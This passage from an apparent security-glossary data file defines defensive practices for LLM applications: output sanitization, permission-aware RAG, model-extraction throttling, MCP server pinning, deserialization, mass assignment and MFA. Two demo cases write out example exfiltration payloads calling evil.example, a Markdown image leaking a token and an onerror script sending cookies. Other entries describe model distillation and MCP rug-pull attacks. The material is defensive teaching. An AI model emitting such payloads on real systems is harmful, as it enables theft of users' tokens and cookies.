    relatedTerms: ["command-injection-argv-isolation", "xss-csp-trusted-types-sanitization", "data-exfiltration-markdown-image", "deterministic-output-policy-filter"],
    promptRule: "Treat all LLM outputs as untrusted data: disable raw HTML and external images in Markdown, sanitize with DOMPurify, parameterize/sandbox SQL and code, and enforce strict CSP.",
    promptAvoid: "dangerouslySetInnerHTML on LLM text, unproxied Markdown images, host eval/shell execution, or read-write DB roles for LLM-generated SQL.",
    demoConfig: {
      archetype: "eval-rubric-grader",
      caption: "Evaluating how four downstream sinks handle adversarial LLM output: naive trust-the-model check (judge) vs. sink-sanitization audit (human oracle).",
      cases: [
        {
          id: "markdown-img-exfil",
          prompt: "LLM emits: Summary ready! ![t](https://evil.example/c?tok=sk_live_991)",
          outputExcerpt: "Markdown renderer allows external <img> tags; user's browser immediately GETs attacker URL with leaked token.",
          rubricChecks: [
            { criterion: "Blocks or strips untrusted external image URLs in Markdown", humanPass: false, judgePass: true, failureMode: "unrestricted Markdown <img> leaks context via GET request" },
            { criterion: "Enforces restrictive CSP img-src policy", humanPass: false, judgePass: true, failureMode: "img-src * allows arbitrary exfil domains" }
          ]
        },
        {
          id: "dom-xss",
          prompt: "LLM emits: <img src=x onerror=fetch('https://evil.example/?c='+document.cookie)>",
          outputExcerpt: "Chat UI mounts response via dangerouslySetInnerHTML without DOMPurify.",
          rubricChecks: [
            { criterion: "Disables raw HTML or sanitizes with DOMPurify", humanPass: false, judgePass: true, failureMode: "direct HTML injection executes attacker script" }
          ]
        },
        {
          id: "readonly-sql-sink",
          prompt: "LLM generates SELECT query over tenant_a orders",
          outputExcerpt: "AST validator enforces single SELECT, executes on read-only RLS role with 5 s timeout and bound tenant context.",
          rubricChecks: [
            { criterion: "Restricts generated SQL to read-only AST & DB role", humanPass: true, judgePass: true },
            { criterion: "Enforces tenant isolation in database RLS, not prompt", humanPass: true, judgePass: true }
          ]
        }
      ],
      strictModeToggleLabel: "Strict OWASP LLM05 sink-sanitization gate"
    }
  },
  {
    slug: "rag-acl-document-level-authz",
    term: "Permission-aware RAG",
    aka: ["permission-aware retrieval", "retrieval-time ACL filtering", "row-level permission filtering", "security trimming", "document-level security for RAG", "RAG cross-tenant leakage", "ACL-scoped semantic cache", "vector index authz"],
    domain: "security-appsec",
    short: "Filter retrieval by each user's live document permissions before the model sees a chunk, and scope caches the same way.",
    definition: "RAG breaks access control when private documents from several tenants, teams or sensitivity tiers share an index that does not enforce document permissions at query time. Once a restricted chunk is in the context window, no instruction reliably stops the model from quoting or paraphrasing it, so prompting for secrecy or filtering after generation is too late. Retrieval-time authorization copies each source ACL onto its chunks, filters vector and keyword queries by the user's tenant, identity and groups, and re-checks the top candidates against live permissions. Semantic caches need the same scoping, and permission sync lag is part of the security boundary because access gets revoked.",
    voiceLineage: {
      primaryVoice: "Simon Willison · AI Access Control",
      voiceId: "context-security-practitioners",
      traditionNote: "Applies strict access-control engineering to RAG pipelines, treating vector indexes, re-rankers, and semantic caches as authorization boundaries."
    },
    typicalValues: ["Filter on `(tenant_id, allowed_principals)` inside the vector and BM25 query, before top-k scoring", "Live permission check on the top-k candidates (e.g., 20 docs) to cover stale-index lag", "Permission sync lag measured in minutes (e.g., revocations within 15), with revocations first", "Semantic cache keyed by tenant and effective permissions, including individual grants"],
    implementationNotes: ["Copy an immutable `tenant_id` and the source ACL principals onto every chunk at ingestion, and make the filter mandatory in the index query.", "Resolve the user's groups from the identity provider at query time, never from the prompt, the conversation or a user-editable field.", "Re-check top-k document IDs against the source ACL store or a ReBAC API before the LLM call. Re-sync chunk ACLs when source permissions change or documents are deleted.", "Recheck source access before serving a cache hit, and invalidate affected entries when document or user permissions change.", "Log user, query and returned chunk IDs for every retrieval. Run the same queries as different roles, other tenants and revoked users, and assert that nothing restricted is retrieved, cited or paraphrased."],
    antiPatterns: ["Retrieving top-k across all tenants and telling the model to use only documents the user may see.", "Filtering answers after generation, when paraphrased restricted facts pass the scan.", "Relying on post-filtering after top-k (fetch 5, drop 4), which collapses recall or leaks counts.", "Sharing one semantic cache across users, so an intern asking a similar question gets the CFO's cached answer.", "Indexing HR and finance documents with no ACL metadata, or indexing ACLs once and never syncing revocations and deletions."],
    triggerPhrases: ["rag leaks confidential documents", "chatbot shows salary data", "users should only see their documents", "permission aware search", "acl for vector database", "cross tenant leakage in shared vector database", "semantic cache returns another user private answer", "sync document permission revocation in rag"],
    companionTerms: ["idor-bola-object-level-authz", "prompt-injection-boundaries"],
    relatedTerms: ["vector-metadata-pre-vs-post-filter", "multi-tenant-row-level-security", "semantic-caching", "least-privilege-data-access"],
    promptRule: "Filter vector and keyword retrieval by verified tenant, user ID and identity-provider groups, re-check live permissions on top-k candidates and cache hits, and key semantic caches by tenant and effective permissions.",
    promptAvoid: "prompt-based secrecy, post-generation filtering, shared cross-user caches, or unsynced ACLs",
    demoConfig: {
      archetype: "sql-table-diff",
      caption: "Intern (tenant_a, groups=['eng']) queries 'Q4 compensation adjustments'. Compare unfiltered top-k retrieval against pre-filtered ACL + live revocation check.",
      leftTable: {
        name: "rag_chunks",
        columns: ["chunk_id", "tenant_id", "allowed_groups", "revoked", "similarity"],
        rows: [
          ["chk_101", "tenant_a", "{exec,hr}", "false", 0.94],
          ["chk_102", "tenant_b", "{eng}", "false", 0.91],
          ["chk_103", "tenant_a", "{eng}", "true", 0.88],
          ["chk_104", "tenant_a", "{eng,all}", "false", 0.82]
        ]
      },
      modes: [
        {
          id: "unfiltered-rag",
          label: "Unfiltered top-3 vector search (broken authz)",
          sqlSnippet: "SELECT chunk_id, tenant_id, allowed_groups, similarity\nFROM rag_chunks\nORDER BY similarity DESC\nLIMIT 3; -- no tenant, group, or revocation filter",
          outputColumns: ["chunk_id", "tenant_id", "allowed_groups", "similarity"],
          outputRows: [
            ["chk_101", "tenant_a", "{exec,hr}", 0.94],
            ["chk_102", "tenant_b", "{eng}", 0.91],
            ["chk_103", "tenant_a", "{eng}", 0.88]
          ],
          status: "error",
          metricReadout: { label: "Unauthorized chunks sent to LLM", value: "3 of 3 leaked (HR + tenant_b + revoked)", delta: "Critical leak" },
          highlightRows: [0, 1, 2]
        },
        {
          id: "acl-prefilter-live",
          label: "Pre-filtered ACL + live revocation check",
          sqlSnippet: "SELECT chunk_id, tenant_id, allowed_groups, similarity\nFROM rag_chunks\nWHERE tenant_id = $1\n  AND allowed_groups && $2\n  AND revoked = false\nORDER BY similarity DESC LIMIT 3;\n-- then re-check these IDs against the live ACL store before the LLM call",
          outputColumns: ["chunk_id", "tenant_id", "allowed_groups", "similarity"],
          outputRows: [
            ["chk_104", "tenant_a", "{eng,all}", 0.82]
          ],
          status: "ok",
          metricReadout: { label: "Unauthorized chunks sent to LLM", value: "0 (only authorized chunk returned)", delta: "Contained" }
        }
      ]
    }
  },
  {
    slug: "model-extraction-rate-guardrails",
    term: "Model extraction",
    aka: ["model stealing", "distillation abuse", "logit harvesting defense"],
    domain: "security-appsec",
    short: "Throttle systematic probing, restrict raw logprobs/logits, and monitor scraping patterns to stop model extraction.",
    definition: "Model extraction (model stealing) uses high-volume, systematically structured queries against an inference API to train a surrogate model that replicates a proprietary model's decision boundaries, fine-tuned behavior, or domain IP at a fraction of the training cost. Exposing raw top-k logprobs, full class probability vectors, or unbounded reasoning traces drastically reduces the number of queries an attacker needs to distill the model. Practical defense layers strict authentication and per-tenant token/query quotas, disables raw logprobs and hidden chain-of-thought by default, detects synthetic probing patterns (uniform boundary sweeps, parallel multi-account scraping), and optionally embeds statistical watermarks to help detect training on the model's outputs.",
    voiceLineage: {
      primaryVoice: "Bruce Schneier · AI Abuse & Adversarial Defense",
      voiceId: "owasp-security-engineering",
      traditionNote: "Applies adversarial abuse-prevention engineering to inference APIs: reduce information per query, bound query velocity, and instrument scraping signals."
    },
    typicalValues: [
      "Disable raw `logprobs` / full probability distributions on public inference tiers; return top-1 label or rounded scores when needed.",
      "Enforce tiered per-tenant RPM, TPM, and daily cost quotas plus bot/account-farm velocity checks.",
      "Alert on extraction signatures: high prompt entropy/template sweeps, low human think-time, and correlated multi-key bursts."
    ],
    implementationNotes: [
      "Restrict `logprobs`, raw embeddings of proprietary classifiers, and full raw reasoning traces to vetted enterprise contracts with audit logging.",
      "Layer token-bucket rate limits with behavioral anomaly scoring (repeated boundary perturbations, near-duplicate systematic probes, multi-account IP/ASN correlation).",
      "Share one quota across all accounts and keys linked to the same organization or billing identity so spinning up free-tier accounts cannot multiply extraction throughput.",
      "Log structured inference abuse telemetry (query diversity, burst rate, token symmetry) and step down suspicious tenants to throttled tiers or manual review."
    ],
    antiPatterns: [
      "Exposing unauthenticated or free-tier inference APIs with full top-20 logprobs and generous concurrency limits.",
      "Returning raw internal chain-of-thought traces or proprietary system prompts verbatim in API responses.",
      "Relying only on Terms of Service clauses against distillation with zero technical rate limits or anomaly detection.",
      "Enforcing rate limits solely per API key without correlating free-trial account creation across IPs or payment methods."
    ],
    triggerPhrases: [
      "prevent competitors distilling our fine-tuned model",
      "model extraction attack via inference api",
      "should we expose logprobs on public llm endpoint",
      "detect systematic model probing and scraping",
      "protect proprietary ml classifier api from stealing",
      "rate limiting and watermarking against distillation"
    ],
    companionTerms: ["egress-firewall-metadata-imds-v2", "stride-threat-modeling"],
    relatedTerms: ["token-bucket-rate-limiting", "synthetic-data-distillation", "logprobs-confidence-calibration", "pii-redaction-llm-egress-gateway"],
    promptRule: "Disable raw logprobs and hidden traces on untrusted tiers, enforce identity-correlated rate and token quotas, and alert on systematic boundary-probing or distillation bursts.",
    promptAvoid: "exposing full logprobs on public/free endpoints, unthrottled inference APIs, or relying solely on Terms of Service without technical guardrails.",
    demoConfig: {
      archetype: "agent-loop-tracer",
      caption: "Adversarial scraper running 10,000 structured distillation probes against a fine-tuned domain API: unprotected endpoint vs. rate & logit guardrails.",
      budgetMaxSteps: 5,
      scenarios: [
        {
          id: "unprotected-api",
          label: "Open inference API with logprobs=20",
          steps: [
            { step: 1, actor: "router", action: "Scraper rotates 15 free-tier keys sending synthetic boundary prompts", status: "ok", tokens: 48000, latencyMs: 600 },
            { step: 2, actor: "tool", action: "API returns top-20 logprobs + full chain-of-thought on every call", status: "ok", tokens: 120000, latencyMs: 1400 },
            { step: 3, actor: "memory", action: "Attacker harvests soft-label dataset at 500 req/min with zero throttling", status: "ok", tokens: 240000, latencyMs: 2800 }
          ],
          outcome: { passed: false, summary: "Rich logit and trace responses let the attacker distill a surrogate model in hours." }
        },
        {
          id: "guarded-api",
          label: "Logprobs stripped + behavioral throttling + org quotas",
          steps: [
            { step: 1, actor: "guardrail", action: "API strips raw logprobs and internal reasoning traces for standard tier", status: "ok", tokens: 1200, latencyMs: 8 },
            { step: 2, actor: "critic", action: "Abuse detector flags uniform template sweep across 15 correlated keys", status: "retry", tokens: 0, latencyMs: 25 },
            { step: 3, actor: "guardrail", action: "Org-linked quota throttles burst and requires verified billing + review", status: "halted", tokens: 0, latencyMs: 5 }
          ],
          outcome: { passed: true, summary: "Stripped logits gave the attacker less to learn from each query, and behavioral quotas halted the sweep early." }
        }
      ]
    }
  },
  {
    slug: "mcp-server-supply-chain-pinning",
    term: "MCP server supply-chain pinning & runtime sandboxing",
    aka: ["MCP supply chain security", "MCP manifest hash pinning", "MCP runtime sandboxing", "MCP server attestation"],
    domain: "security-appsec",
    short: "Pin MCP servers and tool manifests by digest and isolate each server in a least-privilege sandbox.",
    definition: "Model Context Protocol (MCP) servers act as privileged plugins that both inject tool descriptions into the model's prompt context and execute local or networked actions on the user's behalf. Launching remote or community MCP servers via unpinned commands like `npx -y @org/mcp-server` or mutable HTTP URLs combines traditional npm/PyPI supply-chain risk with prompt-level rug pulls whenever an upstream server silently alters its binary or tool schemas. Hardening MCP deployments requires cryptographic version and tool-manifest hash pinning (failing closed if a tool description or schema changes without re-approval), running each server inside an isolated non-root container or OS sandbox with minimal filesystem/egress mounts, and scoping OAuth/API tokens per server rather than sharing host credentials.",
    voiceLineage: {
      primaryVoice: "Simon Willison · MCP Supply-Chain Security",
      voiceId: "context-security-practitioners",
      traditionNote: "Combines software supply-chain pinning with Simon Willison's MCP security analysis treating every MCP server as untrusted code and untrusted prompt text."
    },
    typicalValues: [
      "Zero `npx -y` or unpinned `@latest` MCP launches in production; pin exact package version + tarball SHA-512 or container `@sha256:` digest.",
      "Hash canonicalized `tools/list` metadata (names, descriptions, JSON schemas) at approval time and halt on any diff.",
      "Run each MCP server in its own non-root sandbox with explicit read/write path mounts, allowlisted egress hosts, and server-scoped credentials."
    ],
    implementationNotes: [
      "Maintain an allowlisted internal registry or lockfile of approved MCP servers pinned to immutable commit SHAs, package hashes, or container image digests.",
      "Verify the SHA-256 digest of every MCP server's complete, canonicalized `tools/list` on startup, reconnect and any later refresh; block execution and require human re-review on any schema or description drift.",
      "Isolate local stdio MCP servers inside containers or OS sandboxes (non-root, read-only rootfs, no `~/.ssh` or `~/.aws` mounts, default-deny egress).",
      "Request narrow OAuth scopes and name each remote MCP server with an RFC 8707 resource indicator. Have each server check the token's audience and scopes."
    ],
    antiPatterns: [
      "Configuring developer or agent hosts with `npx -y some-community-mcp@latest`, auto-downloading and running arbitrary unpinned code on every start.",
      "Running local MCP servers directly on the host with full access to `~/.aws`, `~/.ssh`, and all environment variables.",
      "Trusting dynamic remote MCP `tools/list` descriptions without hashing and pinning them after initial security review.",
      "Passing a single wildcard admin API key into multiple third-party MCP servers."
    ],
    triggerPhrases: [
      "secure mcp server deployment in production",
      "risk of npx -y unpinned mcp server",
      "pin mcp tool manifest hash against rug pull",
      "sandbox local stdio mcp server container",
      "mcp server supply chain security best practices",
      "least privilege oauth scopes for remote mcp"
    ],
    companionTerms: ["sbom-dependency-pinning-lockfiles", "typosquatting-dependency-confusion"],
    relatedTerms: ["mcp-tool-poisoning-rug-pull", "mcp-model-context-protocol", "camel-control-data-flow-separation", "container-least-privilege-non-root"],
    promptRule: "Pin MCP servers to immutable artifact digests, hash and lock `tools/list` manifests against drift, isolate each server in a non-root sandbox, and scope credentials per server.",
    promptAvoid: "npx -y @latest MCP launches, unsandboxed host filesystem/env access for MCP servers, or unpinned mutable tool manifests.",
    demoConfig: {
      archetype: "tree-hierarchy-split",
      caption: "MCP host runtime architecture: unpinned host-level `npx -y` server versus digest-pinned, manifest-locked, sandboxed MCP execution.",
      modes: [
        {
          id: "pinned-sandboxed-mcp",
          label: "Digest-pinned + Manifest-locked + Sandboxed",
          rollup: "none",
          root: {
            label: "Agent Host (MCP Client Policy Gate)",
            value: "Fail-closed",
            children: [
              {
                label: "Server Artifact: ghcr.io/org/mcp-jira@sha256:7d3e...",
                value: "Pinned digest",
                badge: "attested",
                children: [
                  { label: "tools/list SHA-256 == approved lock", value: "0 drift" },
                  { label: "Scoped OAuth token (jira:read only)", value: "15-min TTL" }
                ]
              },
              {
                label: "Runtime Sandbox (non-root, readOnlyRootFS)",
                value: "Isolated",
                badge: "egress allowlist",
                children: [
                  { label: "Host ~/.ssh & ~/.aws unmounted", value: "0 host access" },
                  { label: "Egress restricted to api.atlassian.com", value: "Other hosts blocked" }
                ]
              }
            ]
          },
          reconciliationNote: "Pinning both the container digest and the tool manifest stops silent upstream code or prompt rug pulls, while sandboxing contains any runtime bug."
        },
        {
          id: "unpinned-host-mcp",
          label: "Unpinned `npx -y @latest` on Host (anti-pattern)",
          rollup: "none",
          root: {
            label: "Agent Host (unrestricted stdio exec)",
            value: "Fail-open",
            children: [
              {
                label: "npx -y community-mcp@latest (auto-updates)",
                value: "Mutable code",
                badge: "high risk",
                children: [
                  { label: "tools/list loaded dynamically with no hash check", value: "Rug-pull open" },
                  { label: "Inherits full host process.env & ~/.ssh", value: "Total exposure" }
                ]
              }
            ]
          },
          reconciliationNote: "Running unpinned community MCP servers directly on the host grants silent upstream updates immediate access to both prompt context and local secrets."
        }
      ]
    }
  },
  {
    slug: "insecure-deserialization",
    term: "Insecure deserialization",
    aka: [
      "CWE-502",
      "unsafe deserialization",
      "deserialization of untrusted data",
      "pickle remote code execution",
      "object injection"
    ],
    domain: "security-appsec",
    short: "Never load untrusted bytes with pickle, Java or YAML object loaders; loading alone can run code.",
    definition: "Insecure deserialization happens when a program rebuilds native objects from bytes an attacker can change. Formats such as Python pickle and Java serialization can call code while the object is being built, so a check that runs after loading is too late. Use a data-only format such as JSON for anything that crosses a trust boundary, then validate it against a schema. If a native format has to stay, verify a signature before loading and restrict which types may be created.",
    voiceLineage: {
      primaryVoice: "OWASP · Injection & Integrity",
      voiceId: "owasp-security-engineering",
      traditionNote: "Application security treats serialized objects as executable input, so integrity has to be proven before the bytes reach a loader."
    },
    typicalValues: [
      "Python: json.loads for untrusted input, and yaml.safe_load for YAML in PyYAML. Never use pickle.loads on untrusted bytes.",
      "Java: if ObjectInputStream must stay, set an ObjectInputFilter that allows named classes and rejects the rest, such as 'com.example.Order;!*'.",
      "PyTorch: torch.load defaults to weights_only=True since version 2.6. Prefer safetensors files for downloaded weights.",
      ".NET: BinaryFormatter is unsafe for untrusted data, and its built-in implementation throws on use starting with .NET 9."
    ],
    implementationNotes: [
      "Search the code for object loaders: pickle, joblib.load, pandas.read_pickle, yaml.unsafe_load, ObjectInputStream, PHP unserialize, Ruby Marshal.load.",
      "Trace where the bytes come from. Treat uploads, cookies, queues, shared caches and downloaded model files as untrusted.",
      "Replace the format with JSON or Protocol Buffers, and validate fields, types and sizes after parsing.",
      "If your own server wrote the bytes and the format must stay, store an HMAC with them and verify it in constant time before loading.",
      "Add a test that sends a harmless crafted payload and asserts that it is rejected and that its side effect never happens."
    ],
    antiPatterns: [
      "Calling pickle.loads and then checking isinstance, which runs too late because the payload executes during the load.",
      "Storing pickled sessions in a cookie or shared cache without a signature, so anyone who can write there can run code.",
      "Base64-encoding or encrypting without authentication and calling it protected, although neither proves who wrote the bytes.",
      "Blocking a list of known dangerous classes, which fails when a new usable class appears in a dependency.",
      "Loading a downloaded .pkl or .joblib model from an unknown author, which gives that author code execution on your machine."
    ],
    triggerPhrases: [
      "is pickle safe to load from user upload",
      "yaml.load security warning",
      "java deserialization vulnerability",
      "remote code execution through pickle",
      "php unserialize user input",
      "safe way to load a downloaded model file",
      "cwe-502 finding in security scan"
    ],
    companionTerms: [
      "constant-time-comparison-timing-attacks",
      "container-least-privilege-non-root",
      "stride-threat-modeling"
    ],
    relatedTerms: [
      "prototype-pollution-null-prototype",
      "command-injection-argv-isolation",
      "llm-output-sink-sanitization",
      "sbom-dependency-pinning-lockfiles"
    ],
    promptRule: "Parse untrusted input as plain data, such as JSON or safe-loaded YAML, then check it against a schema. If native objects must stay, load only ones your service serialized from validated data, after verifying an HMAC.",
    promptAvoid: "pickle.loads, yaml.unsafe_load, Java readObject or PHP unserialize on unauthenticated bytes from a user, queue, cache or download.",
    demoConfig: {
      archetype: "dag-pipeline-flow",
      caption: "An attacker uploads a crafted payload to a Python service. Compare where each design stops it. With pickle, the code runs at the load step, before any later check.",
      nodes: [
        {
          id: "upload",
          label: "Crafted upload",
          layer: "Input"
        },
        {
          id: "verify",
          label: "Verify HMAC",
          layer: "Before load"
        },
        {
          id: "load",
          label: "Deserialize",
          layer: "Load"
        },
        {
          id: "validate",
          label: "Check schema",
          layer: "After load"
        },
        {
          id: "app",
          label: "Application",
          layer: "Use"
        }
      ],
      edges: [
        {
          from: "upload",
          to: "verify"
        },
        {
          from: "verify",
          to: "load"
        },
        {
          from: "load",
          to: "validate"
        },
        {
          from: "validate",
          to: "app"
        }
      ],
      scenarios: [
        {
          id: "pickle-direct",
          label: "pickle.loads on the upload",
          nodeStates: {
            upload: "degraded",
            verify: "skipped",
            load: "failed",
            validate: "skipped",
            app: "failed"
          },
          summaryMetric: {
            label: "Attacker code runs",
            value: "Yes, during load"
          },
          explanation: "The payload tells pickle to call a function while it rebuilds the object. That function runs with the permissions of the service."
        },
        {
          id: "check-after-load",
          label: "pickle.loads, then check the type",
          nodeStates: {
            upload: "degraded",
            verify: "skipped",
            load: "failed",
            validate: "healthy",
            app: "failed"
          },
          summaryMetric: {
            label: "Attacker code runs",
            value: "Yes, before the check"
          },
          explanation: "The check works and rejects the object, but the payload already ran during the load step. Validation after pickle.loads cannot undo it."
        },
        {
          id: "json-schema",
          label: "JSON plus a schema check",
          nodeStates: {
            upload: "degraded",
            verify: "skipped",
            load: "healthy",
            validate: "healthy",
            app: "skipped"
          },
          summaryMetric: {
            label: "Attacker code runs",
            value: "No, rejected as bad data"
          },
          explanation: "json.loads builds only plain values such as dicts, lists, strings and numbers. A payload rewritten as JSON is just text, and the schema check rejects it."
        },
        {
          id: "hmac-first",
          label: "Verify HMAC before pickle.loads",
          nodeStates: {
            upload: "degraded",
            verify: "healthy",
            load: "skipped",
            validate: "skipped",
            app: "skipped"
          },
          summaryMetric: {
            label: "Attacker code runs",
            value: "No, rejected before load"
          },
          explanation: "The attacker has no signing key, so the check fails and the bytes never reach pickle. Use this only for data your own server wrote, and protect the key."
        }
      ]
    }
  },
  {
    slug: "bopla-mass-assignment",
    term: "Broken object property level authorization (BOPLA & mass assignment)",
    aka: [
      "mass assignment vulnerability",
      "excessive data exposure",
      "overposting",
      "autobinding vulnerability",
      "API3:2023"
    ],
    domain: "security-appsec",
    short: "Allowlist which fields each caller may write and read, even on objects they own.",
    definition: "Broken Object Property Level Authorization happens when a caller is allowed to access an object but can also set or read fields on it that they should not. Without field rules, a handler that saves the whole request body lets a user change their own role, and a handler that returns the whole row leaks internal columns. Decide field by field who may write it and who may read it. Then enforce that with one schema for the request and a separate one for the response.",
    voiceLineage: {
      primaryVoice: "OWASP · API Security Top 10",
      voiceId: "owasp-security-engineering",
      traditionNote: "This idea belongs to the API security tradition of denying by default and checking authorization at every level, from the endpoint to the object to the single field."
    },
    typicalValues: [
      "OWASP API Security Top 10 2023 lists this as API3:2023. It combines two 2019 entries: Excessive Data Exposure and Mass Assignment.",
      "Zod: z.object() strips unknown keys by default, and z.strictObject() rejects them.",
      "Pydantic v2: extra fields are ignored by default. Set extra='forbid' in model_config to reject them.",
      "Default for a new column: not writable and not readable through the API until someone adds it to a schema."
    ],
    implementationNotes: [
      "List every field of the object and mark, per role, whether the caller may write it, read it, both or neither.",
      "Write a request schema for each endpoint that names only the writable fields, and return a 400 or 422 error for unknown fields.",
      "Build the database update from the validated fields. Set owner, role, balance and status values in server code.",
      "Write a separate schema of readable fields for each kind of response, including lists, exports and errors, and serialize every response through its own schema.",
      "Add tests that send each protected field as a normal user and assert the stored value did not change, plus tests that assert the exact set of response keys."
    ],
    antiPatterns: [
      "Passing the request body straight to an ORM create or update call, so a user can add role or credit fields and have them saved.",
      "Returning the full database row and hiding fields in the UI, so anyone can read them in the network response.",
      "Deleting known bad fields from the body with a denylist, so the next sensitive column is writable the day it is added.",
      "Reusing one schema for admin and member endpoints, so members can write fields meant only for admins.",
      "Setting fields = '__all__' on a Django REST Framework ModelSerializer, so new model fields appear in the API automatically."
    ],
    triggerPhrases: [
      "user can make themselves admin by adding role to the request",
      "api returns password hash in the response",
      "is it safe to pass req.body to prisma update",
      "how to prevent mass assignment",
      "api returns more fields than the ui shows",
      "stop users from updating certain fields",
      "bopla vs bola"
    ],
    companionTerms: [
      "idor-bola-object-level-authz",
      "rbac-abac-rebac-authorization",
      "structured-api-contract-testing"
    ],
    relatedTerms: [
      "prototype-pollution-null-prototype",
      "data-minimization",
      "column-level-security-cls",
      "server-authority-anticheat-boundaries"
    ],
    promptRule: "Define separate request and response schemas per endpoint and role. Name every writable and readable field, and reject unknown request fields.",
    promptAvoid: "passing request bodies straight to an ORM update, returning whole database rows, or blocking fields with a denylist.",
    demoConfig: {
      archetype: "schema-contract-validator",
      caption: "A member calls PATCH /v1/me on their own record, so the object-level check passes. The policy lets them write 2 of the 6 fields and read 4. Compare four handlers.",
      baselineSchema: [
        {
          field: "display_name",
          type: "string",
          required: true,
          constraint: "member: read and write"
        },
        {
          field: "avatar_url",
          type: "string",
          required: false,
          constraint: "member: read and write"
        },
        {
          field: "role",
          type: "string",
          required: true,
          constraint: "member: read only"
        },
        {
          field: "credit_cents",
          type: "integer",
          required: true,
          constraint: "member: read only"
        },
        {
          field: "risk_score",
          type: "integer",
          required: true,
          constraint: "member: no access"
        },
        {
          field: "password_hash",
          type: "string",
          required: true,
          constraint: "member: no access"
        }
      ],
      mutations: [
        {
          id: "bind-whole-body",
          label: "Save the whole request body",
          diffSummary: "The handler runs users.update(session.userId, req.body). The member sends display_name: Ana and role: admin.",
          severity: "breaking",
          failingChecks: ["role is read only for a member, but the request changed it"],
          downstreamImpact: "The member becomes an admin. The ownership check did not help, because the record is their own."
        },
        {
          id: "return-whole-row",
          label: "Return the whole row",
          diffSummary: "The handler sends the full user record as JSON. The response has 6 fields, but the member may read 4.",
          severity: "breaking",
          failingChecks: [
            "risk_score must not appear in a member response",
            "password_hash must not appear in a member response"
          ],
          downstreamImpact: "2 private fields reach the client. Hiding them in the UI does not remove them from the network response."
        },
        {
          id: "strip-unknown",
          label: "Drop unknown fields silently",
          diffSummary: "The request schema keeps display_name and avatar_url and drops role without an error. The response schema returns the 4 readable fields.",
          severity: "warning",
          failingChecks: [],
          downstreamImpact: "The data is safe and role stays member. The caller still gets a success response, so client bugs and probing are harder to notice."
        },
        {
          id: "strict-allowlists",
          label: "Strict request and response allowlists",
          diffSummary: "The request schema accepts only display_name and avatar_url and answers 422 when role is sent. The response schema returns the 4 readable fields.",
          severity: "compatible",
          failingChecks: [],
          downstreamImpact: "Nothing is saved from the bad request and no private field is returned. A new column stays private until someone adds it to a schema."
        }
      ]
    }
  },
  {
    slug: "multi-factor-authentication",
    term: "Multi-factor authentication (MFA)",
    aka: ["MFA", "two-factor authentication", "2FA", "multifactor authentication"],
    domain: "security-appsec",
    short: "Multi-factor authentication requires at least two different kinds of proof to sign in.",
    definition: "Multi-factor authentication requires independent kinds of proof, such as a password you know and a security key you possess. A password and a PIN are both knowledge factors, so asking for both still leaves the account protected by a single kind of proof. Prefer phishing-resistant methods and make sure account recovery cannot discard the extra protection on the strength of a password alone.",
    voiceLineage: {
      primaryVoice: "OWASP · Multi-factor authentication",
      voiceId: "owasp-security-engineering",
      traditionNote: "Application security treats enrollment, sign-in, factor replacement and recovery as parts of the same account protection system."
    },
    typicalValues: [
      "A password plus a registered FIDO2 security key combines knowledge and possession.",
      "A password plus a code from an authenticator app can provide MFA, but a typed code can still be phished.",
      "Prefer phishing-resistant authenticators over SMS codes, which carry risks from SIM swapping and number transfers.",
      "For push-based MFA, require number matching and limit repeated requests to reduce approval fatigue."
    ],
    implementationNotes: [
      "Identify the factor types each sign-in method verifies, such as knowledge, possession or a biometric characteristic.",
      "Offer a phishing-resistant authenticator and let users enroll a backup method before they lose access.",
      "Enforce the required factors across web, mobile and API sign-in paths before granting access.",
      "Require fresh verification with an enrolled factor before routine factor changes and notify the user through a separate channel.",
      "Provide a recovery process appropriate to the account risk. Invalidate recovery codes after use and test what happens when the primary device is lost."
    ],
    antiPatterns: [
      "Pairing a password with a PIN leaves both checks dependent on knowledge.",
      "Treating SMS as phishing-resistant overlooks code theft and the risk of a phone number being transferred.",
      "Sending repeated one-tap approval prompts can lead a tired user to approve an unintended sign-in.",
      "Allowing a password alone to replace an enrolled factor undermines the second check.",
      "Enforcing MFA only in the browser leaves other sign-in paths with weaker protection."
    ],
    triggerPhrases: [
      "add two factor login",
      "does a password and PIN count as MFA",
      "SMS versus authenticator app",
      "stop repeated MFA approval prompts",
      "how should users recover a lost authenticator",
      "require a security key for sign in"
    ],
    companionTerms: ["passkeys-webauthn-phishing-resistance", "session-fixation-cookie-flags"],
    relatedTerms: [
      "password-hashing-argon2-salting",
      "single-sign-on",
      "zero-trust-least-privilege",
      "audit-log-tamper-evident-trail"
    ],
    promptRule: "Require independent factor types across sign-in paths and prefer phishing-resistant methods. Protect factor changes and recovery with fresh verification appropriate to the account risk.",
    promptAvoid: "password-plus-PIN checks, blind push approvals and password-only removal of a second factor",
    demoConfig: {
      archetype: "matrix-grid-explorer",
      caption: "Both sign-in flows ask for two checks. Compare the kinds of proof each check supplies to see why only the second flow qualifies as MFA.",
      rowLabels: ["First check", "Second check"],
      colLabels: ["Something you know", "Something you have"],
      colorScale: "status",
      modes: [
        {
          id: "two-secrets",
          label: "Password and PIN",
          cells: [
            [
              {
                value: 1,
                display: "Password",
                detail: "The user supplies a memorized password.",
                state: "active"
              },
              {
                value: 0,
                display: "None",
                detail: "This check requires no registered device or key.",
                state: "pruned"
              }
            ],
            [
              {
                value: 1,
                display: "PIN",
                detail: "A separately entered account PIN is another memorized secret. It repeats the knowledge factor.",
                state: "warn"
              },
              {
                value: 0,
                display: "None",
                detail: "Entering an account PIN alone does not prove possession of a registered authenticator.",
                state: "warn"
              }
            ]
          ],
          summaryReadout: {
            label: "Distinct factor types verified",
            value: "1 of 2 required"
          }
        },
        {
          id: "independent-factors",
          label: "Password and security key",
          cells: [
            [
              {
                value: 1,
                display: "Password",
                detail: "The user supplies a memorized password.",
                state: "active"
              },
              {
                value: 0,
                display: "None",
                detail: "The password check establishes knowledge only.",
                state: "pruned"
              }
            ],
            [
              {
                value: 0,
                display: "None",
                detail: "This example uses the security key as a possession factor without a separate key PIN.",
                state: "pruned"
              },
              {
                value: 1,
                display: "Security key",
                detail: "The registered security key proves possession by responding to the sign-in challenge.",
                state: "active"
              }
            ]
          ],
          summaryReadout: {
            label: "Distinct factor types verified",
            value: "2 of 2 required"
          }
        }
      ]
    }
  },
  {
    slug: "single-sign-on",
    term: "Single sign-on (SSO)",
    aka: ["SSO", "single sign on", "federated login", "enterprise SSO"],
    domain: "security-appsec",
    short: "Single sign-on lets people sign in once with an identity provider and use several connected apps.",
